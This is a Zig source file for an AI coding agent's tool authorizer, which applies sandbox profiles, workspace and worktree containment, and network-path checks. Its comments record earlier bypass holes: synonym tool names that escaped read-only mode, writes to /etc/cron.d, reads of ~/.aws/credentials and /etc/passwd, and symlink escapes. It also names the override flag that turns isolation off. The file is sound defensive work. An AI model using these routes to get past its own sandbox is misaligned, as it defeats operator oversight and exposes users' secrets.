const std = @import("std");
const rt = @import("zcode_runtime");
const builtin = @import("builtin");
const env_mod = @import("env.zig");
const arg_parse = @import("../tools/arg_parse.zig");
const mcp_name = @import("mcp_name.zig");
const sandbox_settings = @import("sandbox_settings.zig");

pub const Decision = struct {
    allowed: bool,
    reason: []const u8,
    /// True when the refusal came from the worktree-isolation boundary rather
    /// than from workspace containment or a profile rule. The caller turns it
    /// into the documented tool error that "names the worktree and says how
    /// to proceed", which needs both paths and therefore an allocator this
    /// module does not have.
    worktree_isolation: bool = false,
};

/// What counts as in-bounds for one tool call, beyond `cwd` itself.
///
/// Three documented rules move this boundary, and keeping them in one struct
/// is what stops them being applied in two different orders at the two call
/// sites that judge a tool's paths (`agent_tools.executeToolCall`'s gate and
/// its `rewrittenArgsRefusal` re-check).
pub const Bounds = struct {
    /// Extra workspace roots (`--add-dir` / `/add-dir` /
    /// `permissions.additionalDirectories`). Paths inside any of them are
    /// in-bounds exactly like paths inside `cwd`.
    extra_dirs: []const []const u8 = &.{},
    /// Roots that are OUT of bounds for the file-edit tools however the rest
    /// of the boundary reads -- the main checkout of a session isolated in a
    /// worktree. Docs (worktrees, "How Claude Code enforces isolation"):
    /// "Claude Code blocks an `Edit`, `Write`, or `NotebookEdit` that targets
    /// a path in the main checkout."
    out_of_bounds_dirs: []const []const u8 = &.{},
    /// True when THIS call's tool carries a BARE allow rule that widens the
    /// in-bounds set to the whole filesystem for it.
    ///
    /// Docs (permissions, "Allow a file tool outside the working
    /// directories"): "With an `Edit(*)`, `Write(*)`, or `NotebookEdit(*)`
    /// allow rule, you pre-approve the tool only in the working directories.
    /// To pre-approve paths outside them too, write the bare name of each
    /// tool you want, such as `Edit` or `Read`." The caller decides -- it is
    /// the side that holds the rule store and the settings keys that take the
    /// grant back (`permissions.blockWritesOutsideWorkingDirectories`).
    ///
    /// It widens containment only. The path-safety floor, the policy
    /// `blocked_tools` list and the deny/ask rules all run elsewhere and are
    /// untouched, which is what keeps "Some calls still aren't pre-approved,
    /// such as writes to protected paths" true.
    tool_unbounded_by_allow_rule: bool = false,
};

/// Lightweight recent-sandbox-violation counter that backs the prompt-line
/// footer hint ("N sandbox violations (ctrl+o for details)"). The reference's
/// SandboxPromptFooterHint subscribes to a violation store and shows a single
/// transient hint with the recent count; we only need the count here -- the
/// "details" are the transcript/tool-trace the user already has.
///
/// Atomic so it stays correct if a sandbox enforcement denial is recorded
/// from a worker thread while the REPL render loop reads it on the main
/// thread. A single hint with a count (not one strip per violation) matches
/// the reference and avoids spamming the footer on a burst of denials.
var recent_violations: std.atomic.Value(usize) = std.atomic.Value(usize).init(0);

/// Increment the recent-violation counter. Called at each sandbox
/// enforcement-denial site so the footer can surface a hint.
pub fn recordViolation() void {
    _ = recent_violations.fetchAdd(1, .monotonic);
}

/// Read the recent-violation count without clearing it. Used by the per-frame
/// footer build to decide whether to show the hint and with what count.
pub fn peekRecentCount() usize {
    return recent_violations.load(.monotonic);
}

/// Read and reset the recent-violation count to zero. Used when the hint is
/// dismissed/acknowledged so the next burst starts fresh.
pub fn takeRecentCount() usize {
    return recent_violations.swap(0, .monotonic);
}

/// Reset the counter to zero. Exposed for tests so cases do not contaminate
/// each other through the module-level atomic.
pub fn resetRecentCount() void {
    recent_violations.store(0, .monotonic);
}

/// True when the sandbox profile name is the "no sandbox" setting.
/// Single source of truth used by the authorizer and the UI footer
/// red-highlight; keep this in lockstep with the profile string used
/// in authorizeToolYolo above.
pub fn isDangerProfile(profile: []const u8) bool {
    return std.mem.eql(u8, profile, "danger-full-access");
}

pub fn authorizeTool(profile: []const u8, cwd: []const u8, tool_name: []const u8, args: []const u8) Decision {
    return authorizeToolYolo(profile, cwd, tool_name, args, false);
}

/// YOLO-aware variant. When `yolo_mode` is true, the sandbox is bypassed
/// entirely (equivalent to `danger-full-access`). This matches user
/// expectation that enabling YOLO means "allow everything, don't ask" --
/// previously the sandbox still hard-blocked writes outside the workspace
/// even in YOLO, which surprised users running `mkdir /Users/…/Projects/`.
pub fn authorizeToolYolo(
    profile: []const u8,
    cwd: []const u8,
    tool_name: []const u8,
    args: []const u8,
    yolo_mode: bool,
) Decision {
    return authorizeToolYoloDirs(profile, cwd, &.{}, tool_name, args, yolo_mode);
}

/// Additional-working-directories variant. Paths inside any directory in
/// `extra_dirs` (registered via `/add-dir`) are treated as in-bounds just
/// like paths inside `cwd`, mirroring the reference's
/// `additionalWorkingDirectories` map (sandbox-adapter.ts:299
/// `allowWrite.push(...additionalDirs)`). `authorizeToolYolo` delegates here
/// with an empty slice so existing call sites and tests stay unchanged.
pub fn authorizeToolYoloDirs(
    profile: []const u8,
    cwd: []const u8,
    extra_dirs: []const []const u8,
    tool_name: []const u8,
    args: []const u8,
    yolo_mode: bool,
) Decision {
    return authorizeToolBounds(profile, cwd, .{ .extra_dirs = extra_dirs }, tool_name, args, yolo_mode);
}

/// The full-boundary variant: every documented rule that moves the in-bounds
/// path set for one call travels in `bounds`. `authorizeToolYoloDirs`
/// delegates here with only `extra_dirs` set, so every existing call site and
/// test keeps its exact behaviour.
pub fn authorizeToolBounds(
    profile: []const u8,
    cwd: []const u8,
    bounds: Bounds,
    tool_name: []const u8,
    args: []const u8,
    yolo_mode: bool,
) Decision {
    // Worktree isolation is checked FIRST, above the yolo and
    // `danger-full-access` bypasses, because it is not a permission: the docs
    // describe it as enforcement a session carries ("You can't turn this
    // check off" for the command-shape check in the same list), and a session
    // that asked for `--worktree` asked for its main checkout to stay
    // untouched whatever mode it later runs in. It only ever applies when a
    // caller actually handed over an out-of-bounds root.
    if (bounds.out_of_bounds_dirs.len > 0 and
        isolationProtectedTool(tool_name) and
        pathsReachInto(cwd, bounds, args))
    {
        return .{
            .allowed = false,
            .reason = "worktree isolation blocks an edit in the main checkout",
            .worktree_isolation = true,
        };
    }

    if (yolo_mode) {
        return .{ .allowed = true, .reason = "" };
    }

    if (std.mem.eql(u8, profile, "danger-full-access")) {
        return .{ .allowed = true, .reason = "" };
    }

    if (workspacePathRequired(tool_name) and
        !bounds.tool_unbounded_by_allow_rule and
        !validateWorkspacePaths(cwd, bounds.extra_dirs, args))
    {
        return .{ .allowed = false, .reason = "sandbox blocks paths outside workspace" };
    }

    if (std.mem.eql(u8, profile, "read-only")) {
        if (readOnlyMutationTool(tool_name)) {
            return .{ .allowed = false, .reason = "read-only sandbox blocks mutations" };
        }

        if (matchesToolName(tool_name, &.{ "shell", "Bash", "bash" })) {
            if (shellSandboxUnavailable(profile)) {
                return .{ .allowed = false, .reason = shell_sandbox_unavailable_reason };
            }
            if (!isReadOnlyShell(args)) {
                return .{ .allowed = false, .reason = "read-only sandbox blocks mutating shell commands" };
            }
        }

        return .{ .allowed = true, .reason = "" };
    }

    if (std.mem.eql(u8, profile, "workspace-write")) {
        if (matchesToolName(tool_name, &.{ "shell", "Bash", "bash" }) and hasForbiddenNetworkCall(args)) {
            return .{ .allowed = false, .reason = "workspace-write sandbox blocks direct network shell calls" };
        }
        if (matchesToolName(tool_name, &.{ "shell", "Bash", "bash" }) and shellSandboxUnavailable(profile)) {
            return .{ .allowed = false, .reason = shell_sandbox_unavailable_reason };
        }
        return .{ .allowed = true, .reason = "" };
    }

    if (std.mem.eql(u8, profile, "no-network")) {
        // bench-r9: `mcp_name.isMcpToolName` covers both MCP name spellings.
        // The `mcp::` test it replaces matched no name this tree builds, so a
        // canonical `mcp__<server>__<tool>` call went straight through a
        // `no-network` profile.
        if (matchesToolName(tool_name, &.{
            "mcp_invoke",
            "WebFetch",
            "web_fetch",
            "WebSearch",
            "web_search",
            "HttpRequest",
            "http_request",
            "OpenPR",
            "open_pr",
        }) or mcp_name.isMcpToolName(tool_name) or talksToMcpServer(tool_name)) {
            return .{ .allowed = false, .reason = "no-network sandbox blocks MCP network calls" };
        }
        if (matchesToolName(tool_name, &.{ "shell", "Bash", "bash" }) and shellSandboxUnavailable(profile)) {
            return .{ .allowed = false, .reason = shell_sandbox_unavailable_reason };
        }
        if (matchesToolName(tool_name, &.{ "shell", "Bash", "bash" }) and hasForbiddenNetworkCall(args)) {
            return .{ .allowed = false, .reason = "no-network sandbox blocks network shell calls" };
        }
        return .{ .allowed = true, .reason = "" };
    }

    return .{ .allowed = false, .reason = "unknown sandbox profile" };
}

/// The path an added directory should be granted under, or null when it must
/// not be granted at all.
///
/// Why the sandbox needs this at all: the docs' write table for a sandboxed
/// command is "The working directory, a per-user temp directory, and
/// directories you've added", and the filesystem-isolation section spells the
/// last one out as "any directories you've added with `--add-dir`,
/// `/add-dir`, or `permissions.additionalDirectories`". The in-process
/// authorizer already honoured that list (`Bounds.extra_dirs`), so without
/// the jail honouring it too the SAME documented write set had two answers
/// depending on which tool asked.
///
/// The list itself travels with the CALL -- `ToolExecutionRequest.extra_dirs`
/// down to the two profile builders in `tools/shell.zig` -- and is
/// deliberately not installed process-wide. zcode runs a second, full
/// `AgentRuntime` on its own thread for every background agent
/// (`agent_runtime.BackgroundCtx.run`), with its own `cwd` and its own
/// additional-directory list, so a module-level `var` both runtimes wrote
/// would decide one agent's documented write set from the other agent's
/// settings, and the child's teardown would clear the parent's grants
/// mid-call. This function stays a pure path transform with no state of its
/// own.
///
/// Two rejections, both of them a MISSING grant rather than a hole in the
/// jail:
///
///   * empty, or not absolute. Seatbelt's `(subpath "...")` filter takes an
///     absolute path and `sandbox-exec` refuses the whole profile otherwise,
///     which would take every Bash call in the session down with it; a
///     relative `--bind` would resolve against bwrap's own cwd rather than
///     the session's.
///   * `realpath` fails. The directory does not exist, or is not reachable,
///     so there is nothing to grant.
///
/// A trailing separator is NOT one of them: `/add-dir /data/shared/` and
/// `"additionalDirectories": ["/data/shared/"]` are ordinary operator
/// spellings, nothing upstream normalises them away (`workspace_dirs.load`
/// trims only blanks, `addSessionWorkingDirectory` dupes an absolute entry
/// verbatim), and the authorizer accepts that root for a `Write`
/// (`absolutePathWithin`). Refusing it here would hand the byte-identical
/// `Bash` redirect no grant at all -- the same one-write-set-two-answers
/// split this function exists to close, reachable by one stray slash. So the
/// input is trimmed instead, which costs nothing: `realpath` strips a
/// trailing separator regardless, and the RESOLVED path is trimmed two lines
/// later for the same reason.
///
/// The RESOLVED path is what comes back, and that is the point. Both backends
/// judge the path the kernel resolved: Seatbelt matches the canonical vnode
/// path, and bwrap's source is resolved before the mount. `--add-dir
/// /tmp/scratch` on macOS, where `/tmp` is a symlink to `/private/tmp`,
/// therefore has to be granted as `/private/tmp/scratch` -- granting the
/// symlinked spelling matches nothing, which is how the file tools and Bash
/// came to disagree about the same added directory: the in-process authorizer
/// resolves before it compares (`resolvedOrJoinedPathWithin`) and the jail
/// did not.
pub fn sandboxGrantPath(raw: []const u8, buf: *[std.fs.max_path_bytes]u8) ?[]const u8 {
    if (raw.len == 0) return null;
    if (!std.fs.path.isAbsolute(raw)) return null;
    // Trim trailing separators, but never the lone root: `trimEnd` on "/"
    // would leave an empty string, and "/" is a legitimate (if extravagant)
    // added directory that both backends accept.
    const sep_set = [_]u8{std.fs.path.sep};
    const trimmed = std.mem.trimEnd(u8, raw, &sep_set);
    const path = if (trimmed.len == 0) raw[0..1] else trimmed;
    const n = std.Io.Dir.realPathFileAbsolute(rt.io, path, buf) catch return null;
    if (n == 0) return null;
    const resolved = buf[0..n];
    if (!std.fs.path.isAbsolute(resolved)) return null;
    if (resolved.len > 1 and resolved[resolved.len - 1] == std.fs.path.sep) {
        return resolved[0 .. resolved.len - 1];
    }
    return resolved;
}

/// Does this profile DESCRIBE an OS-isolated shell? A property of the profile
/// name alone and nothing else -- it does not answer whether the isolation is
/// switched on for this session. Ask `shellSandboxActive` for that.
pub fn requiresEnforcedShellSandbox(profile: []const u8) bool {
    return std.mem.eql(u8, profile, "read-only") or
        std.mem.eql(u8, profile, "workspace-write") or
        std.mem.eql(u8, profile, "no-network");
}

/// Will this session's Bash children really be wrapped in Seatbelt/bwrap?
///
/// Two conditions, and both have to hold. The profile has to describe an
/// isolated shell (`danger-full-access` and `none` do not), and somebody has
/// to have ASKED for the isolation -- `sandbox.enabled` in a settings file, or
/// zcode's own `sandbox` profile named explicitly. The documented default is
/// off ("The sandbox is off by default"), and `sandbox_settings
/// .shellIsolationRequested` is where that sentence lives.
///
/// This is the predicate the shell-sandbox sites ask: whether to build a
/// wrapped execution plan, what the `[shell_result]` contract reports, and
/// whether a missing backend is a problem. It is NOT the predicate the tool
/// authorizer asks about paths, mutations or network tools: those refusals are
/// zcode's own in-process boundary, they do not depend on an OS sandbox being
/// up, and they are unchanged by this.
pub fn shellSandboxActive(profile: []const u8) bool {
    if (!requiresEnforcedShellSandbox(profile)) return false;
    return sandbox_settings.shellIsolationRequested();
}

pub const shell_sandbox_unavailable_reason =
    "sandbox requires an enforced shell isolation backend (sandbox-exec on macOS or bwrap on Linux). Set ZCODE_ALLOW_UNISOLATED_SHELL=1 only for unsafe legacy fallback.";

/// Was isolation asked for and cannot be delivered? The fail-closed case: the
/// operator wants the shell confined, this host has no backend, and no legacy
/// override was set, so the call is refused rather than run unconfined.
///
/// A session that never asked for isolation is NOT this case. Before the
/// sandbox became opt-in, this refusal fired on any host without
/// `sandbox-exec`/`bwrap` whatever the operator had asked for, which turned
/// "no sandbox was wanted" into "Bash does not work here".
pub fn shellSandboxUnavailable(profile: []const u8) bool {
    if (!shellSandboxActive(profile)) return false;
    return !hasShellSandboxBackend(profile) and !allowLegacyUnisolatedShell();
}

pub fn hasShellSandboxBackend(profile: []const u8) bool {
    if (!requiresEnforcedShellSandbox(profile)) return true;

    return switch (builtin.os.tag) {
        .macos => fileExistsAbsolute("/usr/bin/sandbox-exec"),
        .linux => fileExistsAbsolute("/usr/bin/bwrap") or
            fileExistsAbsolute("/bin/bwrap") or
            fileExistsAbsolute("/usr/local/bin/bwrap"),
        else => false,
    };
}

pub fn allowLegacyUnisolatedShell() bool {
    return envFlag("ZCODE_ALLOW_UNISOLATED_SHELL");
}

/// Tools the `read-only` profile refuses outright.
///
/// Every tool_dispatch handler that can change bytes on disk (or drive another
/// agent that can) has to appear here, under EVERY spelling dispatch accepts --
/// `matchesToolName` is exact, so a missing synonym is a hole, not a near miss.
/// `MultiEdit`/`multi_edit`/`file_multi_edit` (tool_dispatch.zig
/// handleFileMultiEdit) were absent while the single-edit `Edit` was blocked,
/// so a read-only sandbox refused `Edit(path=x)` and then happily applied the
/// byte-identical change through `MultiEdit(path=x, edits=[...])`.
///
/// `KillShell`/`KillBash`/`kill_shell` and `BashOutput`/`BashOutputTool`/
/// `bash_output` are the reference-facing spellings dispatch routes to
/// `handleTaskStop`/`handleTaskOutput`. They reached dispatch in the same
/// release that rewrote this list and were missed, so `TaskStop(taskId=t1)`
/// was refused while the byte-equivalent `KillShell(shell_id=t1)` killed the
/// background process tree and rewrote the task record -- a read-only bypass
/// decided purely by which synonym the model emitted.
///
/// `tool_dispatch.zig` carries a test that walks its registration table and
/// fails when one spelling of a handler is listed here and a sibling is not.
pub fn readOnlyMutationTool(tool_name: []const u8) bool {
    return matchesToolName(tool_name, &.{
        "file_write",     "Write",         "write",
        "file_edit",      "Edit",          "edit",
        "MultiEdit",      "multi_edit",    "file_multi_edit",
        "NotebookEdit",   "notebook_edit", "git_apply",
        "GitApply",       "Task",          "task",
        "TaskCreate",     "task_create",   "TaskUpdate",
        "task_update",    "TaskStop",      "task_stop",
        "KillShell",      "KillBash",      "kill_shell",
        "TaskOutput",     "task_output",   "BashOutput",
        "BashOutputTool", "bash_output",   "TaskRun",
        "task_run",       "TeamCreate",    "team_create",
        "TeamDelete",     "team_delete",   "SendMessage",
        "send_message",   "Move",          "move",
        "Copy",           "copy",          "Delete",
        "delete",         "GitCommit",     "git_commit",
        "RunTests",       "run_tests",     "EnterWorktree",
        "enter_worktree", "ExitWorktree",  "exit_worktree",
        "CronCreate",     "cron_create",   "CronDelete",
        "cron_delete",    "OpenPR",        "open_pr",
    });
}

/// Tools whose path arguments must resolve inside the workspace.
///
/// Membership is by dispatch NAME and `matchesToolName` is exact, so every
/// spelling `tool_dispatch.zig`'s registration table accepts has to be listed:
/// a handler reachable under a name that is missing here is simply not
/// contained. `Glob`/`Grep` are included because their `path` argument is a
/// search ROOT -- reading /etc/passwd through `Read` is blocked, so harvesting
/// it through `Grep(path=/etc, pattern=...)` must be too.
///
/// The failure mode this list has is silence: a path-bearing handler that is
/// simply absent is never passed to `validateWorkspacePaths` at all, so it is
/// uncontained with no error anywhere. `AttachContext` (aka `Brief`) was the
/// live instance -- a model-facing tool whose REQUIRED `path` is read straight
/// off disk and returned as content, so `AttachContext(path="~/.aws/
/// credentials")` read a file that `Read` and `Grep` were both blocked from
/// touching. `LSP` was the second, and it hides its target under the
/// camelCase `filePath`. `JsonQuery(path=...)` reads and returns an arbitrary
/// JSON file. `EnterWorktree`/`ExitWorktree` take a `path` that is where a
/// worktree gets created or removed, and `SendUserFile` names a file for the
/// host to hand to the user.
///
/// `tool_dispatch.zig` carries a test that walks its registration table and
/// fails when a handler it has marked path-bearing is missing from here, so
/// the next handler cannot reintroduce the same hole quietly.
pub fn workspacePathRequired(tool_name: []const u8) bool {
    return matchesToolName(tool_name, &.{
        "file_read",      "Read",           "read",
        "file_write",     "Write",          "write",
        "file_edit",      "Edit",           "edit",
        "MultiEdit",      "multi_edit",     "file_multi_edit",
        "NotebookEdit",   "notebook_edit",  "Move",
        "move",           "Copy",           "copy",
        "Delete",         "delete",         "ListDir",
        "list_dir",       "Stat",           "stat",
        "Glob",           "glob",           "Grep",
        "grep",           "GitDiff",        "git_diff",
        "Task",           "task",           "TaskCreate",
        "task_create",    "TaskGet",        "task_get",
        "TaskUpdate",     "task_update",    "TaskList",
        "task_list",      "TaskStop",       "task_stop",
        "KillShell",      "KillBash",       "kill_shell",
        "TaskOutput",     "task_output",    "BashOutput",
        "BashOutputTool", "bash_output",    "TaskRun",
        "task_run",       "TaskPoll",       "task_poll",
        "AttachContext",  "attach_context", "Brief",
        "brief",          "LSP",            "lsp",
        "EnterWorktree",  "enter_worktree", "ExitWorktree",
        "exit_worktree",  "JsonQuery",      "json_query",
        "SendUserFile",   "send_user_file",
    });
}

/// Canonical list of tool-argument keys that carry a filesystem path.
///
/// The dispatch layer accepts several synonyms for the same argument:
/// `file_path` and `notebook_path` alongside `path` (`file_path` is the
/// REQUIRED key in the Read/Write/Edit JSON schemas, so it is the spelling
/// models actually emit -- see tool_schemas.zig and tool_dispatch.zig
/// handleFileRead/handleFileWrite/handleFileEdit/handleFileMultiEdit/
/// handleNotebookEdit), plus `src`/`dst` alongside `from`/`to` for Move and
/// Copy.
///
/// Containment used to list only a subset of them, so
/// `Write(file_path="/etc/cron.d/zz")` walked straight past the workspace
/// check that the byte-identical `Write(path="/etc/cron.d/zz")` was blocked
/// by -- protection was a function of which synonym the model happened to
/// emit, and for in-process file tools this authorizer is the whole
/// filesystem boundary.
///
/// This is the ONE place a path-bearing synonym gets registered. Dispatch
/// MUST stay in sync: whenever tool_dispatch.zig or agent_tools.zig learns a
/// new `getArg(args, "<something>_path")` synonym, add it here in the same
/// change or the sandbox will not see it.
/// `filePath` is the camelCase spelling the LSP tool reads its target under
/// (`tools/lsp.zig` handleLsp: `getArg(req.args, "filePath")`). A key list
/// that only knew the snake_case synonym meant adding `LSP` to the tool list
/// above would still not have contained it.
pub const path_arg_keys = [_][]const u8{
    "path",      "file_path", "notebook_path",
    "filePath",  "from",      "to",
    "src",       "dst",       "output_path",
    "exit_path",
};

/// Public view of the `key=value` scanner used for path arguments. Exposed so
/// the other gates that have to inspect the same arguments (the bypass-immune
/// path-safety floor in core/approval.zig) parse them exactly the way
/// containment does, instead of growing a second, divergent parser that
/// drifts out of sync with `path_arg_keys`.
pub fn pathArg(args: []const u8, key: []const u8) ?[]const u8 {
    return extractArg(args, key);
}

/// The tools a worktree-isolated session's file-edit check covers.
///
/// Docs (worktrees, "How Claude Code enforces isolation"): "**File edits**:
/// Claude Code blocks an `Edit`, `Write`, or `NotebookEdit` that targets a
/// path in the main checkout." The three other checks in that list are about
/// a Bash/PowerShell/Monitor command's working directory and its git
/// redirects, which are judged from command TEXT rather than from a path
/// argument -- a different gate, not this one, so they are deliberately
/// absent here rather than approximated.
///
/// `MultiEdit` is included because it is the legacy spelling of `Edit`
/// (`permission_rules.EDIT_FAMILY_CALLS` treats the two as one family), and
/// every dispatch synonym is listed because `matchesToolName` is exact.
pub fn isolationProtectedTool(tool_name: []const u8) bool {
    return matchesToolName(tool_name, &.{
        "Write",        "write",         "file_write",
        "Edit",         "edit",          "file_edit",
        "MultiEdit",    "multi_edit",    "file_multi_edit",
        "NotebookEdit", "notebook_edit",
    });
}

/// The file tools that READ a path, as the documented
/// outside-the-working-directories grant counts them.
///
/// Docs (permissions, "Allow a file tool outside the working directories"):
/// "To pre-approve paths outside them too, write the bare name of each tool
/// you want, such as `Edit` or `Read`" -- so the grant is not write-only, and
/// `Read` is the name the sentence picks to say so. The read side's take-back
/// key is `permissions.blockReadsOutsideWorkingDirectories` rather than the
/// write one, which is why `agent_tools.bareAllowRuleWidensTool` has to tell
/// the two sets apart instead of asking one question.
///
/// "the bare name of each tool you want" is per tool, so `Grep` and `Glob`
/// are listed in their own right: a bare `Read` allow rule does NOT widen
/// them (`Store.widensToolOutsideWorkspace` matches the canonical call name
/// with no family substitution), it widens `Read`.
pub fn pathReadingFileTool(tool_name: []const u8) bool {
    return matchesToolName(tool_name, &.{
        "Read", "read",         "file_read",
        "Grep", "grep",         "Glob",
        "glob", "NotebookRead", "notebook_read",
    });
}

/// Is `path` a NETWORK path -- one that can reach another computer?
///
/// Docs (permissions, "Network paths"): "A network path is one that can reach
/// another computer: on Windows, a UNC path such as `\\server\share\file`,
/// and on macOS and Linux, a `/net` automount path such as
/// `/net/fileserver/notes.txt`. Looking up such a path can contact the host
/// it names." The consequence this predicate exists for is in the same list:
/// of allow rules, "a rule doesn't pre-approve the read, including a rule for
/// the whole tool, such as `Read`" -- which the bare-name
/// outside-the-working-directories grant would otherwise do, and which the
/// grant's own section names as an exception ("Some calls still aren't
/// pre-approved, such as writes to protected paths and reads from network
/// paths").
///
/// Both shapes are recognised on every platform rather than per target. A
/// double-separator prefix is a UNC path on Windows and an
/// implementation-defined authority on POSIX, and a `/net` automount is a
/// convention rather than a kernel feature -- so the host-reaching reading is
/// the fail-closed one in both directions, and the cost of being wrong is one
/// permission prompt.
pub fn isNetworkPath(path: []const u8) bool {
    const sep = struct {
        fn is(c: u8) bool {
            return c == '/' or c == '\\';
        }
    };
    if (path.len >= 3 and sep.is(path[0]) and sep.is(path[1]) and !sep.is(path[2])) return true;
    if (std.mem.eql(u8, path, "/net") or std.mem.eql(u8, path, "\\net")) return true;
    return std.mem.startsWith(u8, path, "/net/") or std.mem.startsWith(u8, path, "\\net\\");
}

/// Does any path argument of this call name a network path
/// (`isNetworkPath`)? Read through the one `path_arg_keys`/`extractArg` pair
/// every other containment question uses, so the gate cannot be handed a
/// path the dispatcher would open under a spelling it did not look at.
pub fn callNamesNetworkPath(args: []const u8) bool {
    for (path_arg_keys) |key| {
        const value = extractArg(args, key) orelse continue;
        if (isNetworkPath(std.mem.trim(u8, value, " \t\"'"))) return true;
    }
    return false;
}

/// True when any path argument of the call reaches into one of
/// `bounds.out_of_bounds_dirs` from OUTSIDE the session's own directories.
///
/// The mirror image of `validateWorkspacePaths`: that asks "is every path
/// inside the workspace", this asks "does any path reach into a root that is
/// off limits". A relative path is resolved against `cwd` exactly as
/// containment resolves it, so `Write(file_path="../main/x")` from inside the
/// worktree is seen for what it is.
///
/// The workspace wins over the protected root, and it has to: the DEFAULT
/// worktree location is a directory under the repository root, so the
/// worktree is itself "a path in the main checkout" by prefix. Reading the
/// check the other way round would refuse every edit an isolated session
/// makes, including the ones it exists to allow.
fn pathsReachInto(cwd: []const u8, bounds: Bounds, args: []const u8) bool {
    for (path_arg_keys) |key| {
        const value = extractArg(args, key) orelse continue;
        if (pathReachesInto(cwd, bounds.extra_dirs, bounds.out_of_bounds_dirs, value)) return true;
    }
    return false;
}

/// The per-path half of `pathsReachInto`, for a caller that finds its paths
/// somewhere other than a tool's argument blob.
///
/// `core/worktree_isolation.zig` reads a path out of COMMAND TEXT (`git -C
/// <path>`, `cd <path>`, `GIT_DIR=<path>`), so it cannot reuse the argument
/// scan above -- but it must resolve and judge the path identically, including
/// the workspace-wins rule documented there, or the git-redirect check and the
/// file-edit check would disagree about where the worktree ends.
pub fn pathReachesInto(
    cwd: []const u8,
    extra_dirs: []const []const u8,
    out_of_bounds_dirs: []const []const u8,
    raw_path: []const u8,
) bool {
    // Inside the worktree (or an explicitly added directory) -> in bounds.
    if (pathWithinWorkspace(cwd, extra_dirs, raw_path)) return false;
    return pathWithinAnyRoot(cwd, out_of_bounds_dirs, raw_path);
}

/// Does `raw_path` -- absolute, `~`-prefixed, or relative to `cwd` -- REALLY
/// land inside `cwd` or one of `extra_dirs`, once symlinks and `..` are
/// resolved?
///
/// The containment predicate for a caller that judges a path it found outside
/// a tool's argument blob and has no `Bounds` to hand: the auto-attached file
/// context (`core/context.zig`) and the Bash write-target floor
/// (`core/bash_write_containment.zig`). Both used to decide the question with
/// a string compare on the LEXICALLY joined path, which is the one answer a
/// symlink defeats: `<cwd>/inside/link.txt -> /etc/passwd` starts with the
/// workspace prefix and resolves nowhere near it.
///
/// Both halves have to agree, and they answer different attacks:
///
///   * the LEXICAL half (`std.fs.path.resolve`) collapses `..` before the
///     comparison, so `<cwd>/../../etc/passwd` cannot ride in on a prefix
///     match -- which is the hole `absolutePathWithinRoot`'s own fallback
///     would leave for a path that nothing on disk resolves;
///   * the PHYSICAL half (`absolutePathWithinRoot`, on the UNCOLLAPSED path)
///     asks the kernel, so a symlink component is followed exactly as the
///     open will follow it, including a `..` that applies to the LINK's
///     target rather than to its parent directory (`link/../x` with
///     `link -> /etc` is `/x`, not `<cwd>/x`). It also tolerates a root that
///     is itself reached through a symlink (macOS `/tmp` -> `/private/tmp`).
///
/// Fails CLOSED: an empty path, a `~` whose home cannot be resolved, or a
/// path that does not fit the buffers is not contained.
pub fn resolvedPathWithinRoots(
    cwd: []const u8,
    extra_dirs: []const []const u8,
    raw_path: []const u8,
) bool {
    const path = std.mem.trim(u8, raw_path, " \t\"'");
    if (path.len == 0) return false;

    var tilde_buf: [std.fs.max_path_bytes]u8 = undefined;
    const expanded = switch (expandTildePrefix(&tilde_buf, path)) {
        .not_tilde => path,
        .expanded => |abs| abs,
        .unresolvable => return false,
    };

    var join_buf: [std.fs.max_path_bytes * 4]u8 = undefined;
    var join_fba = std.heap.FixedBufferAllocator.init(&join_buf);
    const joined = if (std.fs.path.isAbsolute(expanded))
        expanded
    else
        std.fs.path.join(join_fba.allocator(), &.{ cwd, expanded }) catch return false;

    var norm_buf: [std.fs.max_path_bytes * 4]u8 = undefined;
    var norm_fba = std.heap.FixedBufferAllocator.init(&norm_buf);
    const canonical = std.fs.path.resolve(norm_fba.allocator(), &.{joined}) catch return false;

    return withinAnyRootLexically(cwd, extra_dirs, canonical) and
        withinAnyRootPhysically(cwd, extra_dirs, joined);
}

fn withinAnyRootLexically(cwd: []const u8, extra_dirs: []const []const u8, canonical: []const u8) bool {
    if (absolutePathWithin(cwd, canonical)) return true;
    for (extra_dirs) |root| {
        if (absolutePathWithin(root, canonical)) return true;
    }
    // A root reached through a symlink (macOS `/tmp` -> `/private/tmp`) makes
    // the lexical comparison disagree with the canonical path for a reason
    // that has nothing to do with containment, so compare against the
    // resolved roots too before answering no.
    var root_buf: [std.fs.max_path_bytes]u8 = undefined;
    var root_fba = std.heap.FixedBufferAllocator.init(&root_buf);
    if (realPathAlloc(root_fba.allocator(), cwd)) |resolved| {
        if (absolutePathWithin(resolved, canonical)) return true;
    } else |_| {}
    for (extra_dirs) |root| {
        root_fba.reset();
        if (realPathAlloc(root_fba.allocator(), root)) |resolved| {
            if (absolutePathWithin(resolved, canonical)) return true;
        } else |_| {}
    }
    return false;
}

fn withinAnyRootPhysically(cwd: []const u8, extra_dirs: []const []const u8, joined: []const u8) bool {
    if (absolutePathWithinRoot(cwd, joined)) return true;
    for (extra_dirs) |root| {
        if (absolutePathWithinRoot(root, joined)) return true;
    }
    return false;
}

fn pathWithinAnyRoot(cwd: []const u8, roots: []const []const u8, raw_path: []const u8) bool {
    if (roots.len == 0) return false;
    const path = std.mem.trim(u8, raw_path, " \t\"'");
    if (path.len == 0) return false;

    var tilde_buf: [std.fs.max_path_bytes]u8 = undefined;
    const expanded = switch (expandTildePrefix(&tilde_buf, path)) {
        .not_tilde => path,
        .expanded => |abs| abs,
        // Fail closed in the direction this predicate means: a `~` we cannot
        // resolve is not something we can prove stays OUT of the protected
        // checkout either, so treat it as reaching in.
        .unresolvable => return true,
    };

    var norm_buf: [std.fs.max_path_bytes * 4]u8 = undefined;
    var norm_fba = std.heap.FixedBufferAllocator.init(&norm_buf);
    const canonical = if (std.fs.path.isAbsolute(expanded))
        std.fs.path.resolve(norm_fba.allocator(), &.{expanded}) catch return true
    else
        std.fs.path.resolve(norm_fba.allocator(), &.{ cwd, expanded }) catch return true;

    for (roots) |root| {
        if (absolutePathWithinRoot(root, canonical)) return true;
    }
    return false;
}

fn validateWorkspacePaths(cwd: []const u8, extra_dirs: []const []const u8, args: []const u8) bool {
    for (path_arg_keys) |key| {
        if (extractArg(args, key)) |value| {
            if (!pathWithinWorkspace(cwd, extra_dirs, value)) return false;
        }
    }
    return true;
}

/// Read one tool argument out of the serialized `key=value` blob.
///
/// Delegates to `tools/arg_parse.getArg`, which is the ONLY decoder that
/// understands every form the serializer emits, so the gate and the handler
/// can never disagree about what a tool call says. This used to be a private,
/// near-duplicate copy of that scanner, and the copy was wrong in two
/// independent ways:
///
